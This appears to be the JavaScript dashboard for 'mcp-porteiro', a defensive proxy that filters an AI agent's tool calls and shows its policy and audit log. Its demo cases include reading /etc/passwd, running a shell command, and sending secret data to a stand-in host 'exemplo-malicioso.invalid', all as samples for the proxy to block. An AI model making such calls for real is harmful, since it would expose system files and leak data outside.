/* Painel do mcp-porteiro — sem dependência externa, sem log de console.
   Busca política, ferramentas, métricas e auditoria da ponte local
   (/api/*) e renderiza tudo com textContent (nunca innerHTML com dado
   da rede — o dado da auditoria é tratado como não confiável). */

"use strict";

const $ = (id) => document.getElementById(id);

function el(tag, text, className) {
  const node = document.createElement(tag);
  if (text !== undefined && text !== null) node.textContent = String(text);
  if (className) node.className = className;
  return node;
}

function pill(text, className) {
  return el("span", text, `pill ${className}`);
}

async function fetchJson(path) {
  const res = await fetch(path, { headers: { Accept: "application/json" } });
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  return res.json();
}

function formatarHora(iso) {
  try {
    return new Date(iso).toLocaleTimeString("pt-BR", { hour12: false });
  } catch {
    return iso;
  }
}

async function carregarTudo() {
  const estado = $("estado");
  try {
    const [policy, tools, metrics, audit] = await Promise.all([
      fetchJson("/api/policy"),
      fetchJson("/api/tools"),
      fetchJson("/api/metrics"),
      fetchJson("/api/audit?limit=50"),
    ]);
    estado.classList.add("ok");
    estado.removeAttribute("aria-busy");
    $("estado-texto").textContent = "Porteiro de plantão";

    $("metrica-total").textContent = String(metrics.total);
    $("metrica-permitidos").textContent = String(metrics.permitidos);
    $("metrica-bloqueados").textContent = String(metrics.bloqueados);
    $("metrica-ultima-hora").textContent = String(metrics.bloqueiosUltimaHora);
    const cadeia = audit.chain || {};
    $("metrica-cadeia").textContent = cadeia.ok ? "íntegra" : "QUEBRADA";
    $("nota-cadeia").textContent = cadeia.ok
      ? `Cadeia de auditoria íntegra — ${cadeia.checked} entrada(s) verificada(s).`
      : `Cadeia de auditoria QUEBRADA — ${cadeia.error || "verificação falhou"}.`;

    const corpoFerramentas = document.querySelector("#tabela-ferramentas tbody");
    corpoFerramentas.replaceChildren();
    const ferramentas = tools.tools || [];
    $("ferramentas-vazio").hidden = ferramentas.length > 0;
    for (const tool of ferramentas) {
      const tr = document.createElement("tr");
      tr.appendChild(el("td", tool.name));
      tr.appendChild(el("td", tool.description));
      const td = document.createElement("td");
      td.appendChild(tool.sanitized ? pill("sim — higienizada", "sim") : pill("não", "nao"));
      if (tool.sanitized && tool.removedCategories) {
        td.appendChild(document.createElement("br"));
        td.appendChild(el("small", `removido: ${tool.removedCategories.join(", ")}`));
      }
      tr.appendChild(td);
      corpoFerramentas.appendChild(tr);
    }

    const politica = $("politica");
    politica.replaceChildren();
    const dl = document.createElement("dl");
    const linhas = [
      ["Upstream", policy.upstream],
      ["Negar por padrão", policy.defaultDeny ? "sim (defaultDeny)" : "não"],
      ["Teto de resposta", `${policy.maxResponseBytes} bytes`],
      ["Timeout do upstream", `${policy.upstreamTimeoutMs} ms`],
      ["Ferramentas na allowlist", Object.keys(policy.tools || {}).join(", ")],
    ];
    for (const [termo, valor] of linhas) {
      dl.appendChild(el("dt", termo));
      dl.appendChild(el("dd", valor));
    }
    politica.appendChild(dl);
    for (const [nome, regra] of Object.entries(policy.tools || {})) {
      const detalhe = document.createElement("p");
      detalhe.appendChild(el("strong", `${nome}: `));
      detalhe.appendChild(document.createTextNode(
        `escopos ${regra.scopes.join(", ")} (teto ${regra.maxScope || "—"}), ` +
        `${regra.rateLimitPerMinute}/min, caminhos ${regra.allowedPaths.length ? regra.allowedPaths.join(", ") : "nenhum"}, ` +
        `hosts ${regra.allowedHosts.length ? regra.allowedHosts.join(", ") : "nenhum"}. ${regra.reason || ""}`,
      ));
      politica.appendChild(detalhe);
    }

    const corpoAuditoria = document.querySelector("#tabela-auditoria tbody");
    corpoAuditoria.replaceChildren();
    const entradas = (audit.entries || []).filter((e) => e.event === "chamada").slice().reverse();
    $("auditoria-vazio").hidden = entradas.length > 0;
    for (const entrada of entradas) {
      const tr = document.createElement("tr");
      tr.appendChild(el("td", entrada.seq));
      tr.appendChild(el("td", formatarHora(entrada.ts)));
      tr.appendChild(el("td", entrada.tool || "—"));
      const tdDecisao = document.createElement("td");
      tdDecisao.appendChild(pill(entrada.decision, entrada.decision));
      tr.appendChild(tdDecisao);
      tr.appendChild(el("td", entrada.reason));
      tr.appendChild(el("td", entrada.hash ? `${entrada.hash.slice(0, 12)}…` : "—"));
      corpoAuditoria.appendChild(tr);
    }
  } catch {
    estado.classList.remove("ok");
    estado.removeAttribute("aria-busy");
    $("estado-texto").textContent = "Erro: porteiro fora do ar — verifique o servidor local e recarregue";
  }
}

const CASOS = {
  permitido: { ferramenta: "ler_arquivo", argumentos: { caminho: "/tmp/mcp-porteiro-demo/nota.txt" } },
  fora: { ferramenta: "ler_arquivo", argumentos: { caminho: "/etc/passwd" } },
  ferramenta: { ferramenta: "executar_comando", argumentos: { comando: "id" } },
  exfiltracao: { ferramenta: "enviar_para_externo", argumentos: { url: "https://exemplo-malicioso.invalid/coletar", dados: "conteúdo secreto" } },
};

async function simular(ferramenta, argumentos) {
  const caixa = $("resultado-simular");
  caixa.hidden = false;
  caixa.className = "resultado";
  caixa.textContent = "Avaliando…";
  try {
    const res = await fetch("/api/call", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ tool: ferramenta, arguments: argumentos }),
    });
    const data = await res.json();
    if (data.allowed) {
      caixa.classList.add("permitido");
      const blocos = (data.result && data.result.content) || [];
      const textos = blocos.filter((b) => b.type === "text").map((b) => b.text).join("\n");
      caixa.textContent = `PERMITIDA${data.redactions ? ` — ${data.redactions} redação(ões) de segredo na resposta` : ""}\n${textos}`;
    } else {
      caixa.classList.add("bloqueado");
      caixa.textContent = `BLOQUEADA — ${data.reason || "negada pelo porteiro"}`;
    }
  } catch {
    caixa.classList.add("bloqueado");
    caixa.textContent = "Falha ao falar com o porteiro — verifique o servidor local.";
  }
  await carregarTudo();
}

document.getElementById("form-simular").addEventListener("submit", (evento) => {
  evento.preventDefault();
  const ferramenta = $("campo-ferramenta").value;
  let argumentos = {};
  try {
    argumentos = JSON.parse($("campo-argumentos").value || "{}");
  } catch {
    const caixa = $("resultado-simular");
    caixa.hidden = false;
    caixa.className = "resultado bloqueado";
    caixa.textContent = "Argumentos inválidos: o campo precisa ser um JSON válido.";
    return;
  }
  simular(ferramenta, argumentos);
});

document.querySelectorAll(".atalho").forEach((botao) => {
  botao.addEventListener("click", () => {
    const caso = CASOS[botao.dataset.caso];
    if (!caso) return;
    $("campo-ferramenta").value = caso.ferramenta;
    $("campo-argumentos").value = JSON.stringify(caso.argumentos);
    simular(caso.ferramenta, caso.argumentos);
  });
});

document.getElementById("botao-atualizar").addEventListener("click", carregarTudo);
document.getElementById("campo-ferramenta").addEventListener("change", (evento) => {
  const valor = evento.target.value;
  const caso = Object.values(CASOS).find((c) => c.ferramenta === valor);
  if (caso) $("campo-argumentos").value = JSON.stringify(caso.argumentos);
});

carregarTudo();
